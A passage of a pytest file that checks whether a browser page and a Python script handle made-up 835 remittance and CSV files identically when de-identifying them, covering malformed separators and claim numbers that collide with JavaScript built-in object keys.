               'joined-run-on': (remit(ONE_CLAIM, term='\n')[:-1] + remit(ONE_CLAIM, '|', ':', '~'), di.X12_MIXED),
               'joined-after-bom': (remit(ONE_CLAIM) + '\ufeff'.encode() + remit(ONE_CLAIM, '|', '>', '~\n'), di.X12_MIXED)}


@pytest.mark.parametrize('case', list(STOP_SHAPES))
def test_page_stops_on_an_835_like_the_script(browser, case):
    data, want = STOP_SHAPES[case]
    with pytest.raises(di.Stopped) as e:
        di.run('remit.835', data, None, 42)
    ctx, page, log = open_page(browser, PAGE.as_uri())
    msg = page.evaluate("""async ([b64]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        try { await window.deidentify.run('remit.835', u8, {}, 42); return 'ran'; } catch (e) { return e.message; } }""",
                        [base64.b64encode(data).decode()])
    ctx.close()
    assert msg == str(e.value) == want


@pytest.mark.parametrize('case', ['non-ascii-separator', 'proto-claim-number'])
def test_page_matches_script_on_files_near_the_835_and_code_rules(browser, case):
    """A file whose ISA separator is outside ASCII is read as a CSV by both, and a claim number that is also the
    name of a JavaScript object's built-in key gets its code on the page as in the script. Made up."""
    if case == 'non-ascii-separator':
        data = remit(ONE_CLAIM).decode().replace('*', '\U0001f600').encode()
    else:
        data = ('Enc#,Payer Name,DOS,CPT,Pay Amt\n' + ''.join('%s,SAMPLE PLAN A,03/%02d/2026,99214,82.00\n' % (v, n + 1)
                for n, v in enumerate(['__proto__', 'constructor', '44102', '__proto__', 'toString', '44103']))).encode()
    ctx, page, log = open_page(browser, PAGE.as_uri())
    js = page.evaluate("""async ([b64]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        try { return (await window.deidentify.run('report.csv', u8, {}, 42)).files; } catch (e) { return e.message; } }""",
                       [base64.b64encode(data).decode()])
    ctx.close()
    try:
        py = di.run('report.csv', data, {}, 42)
    except di.Stopped as e:
        py = str(e)
    assert js == py
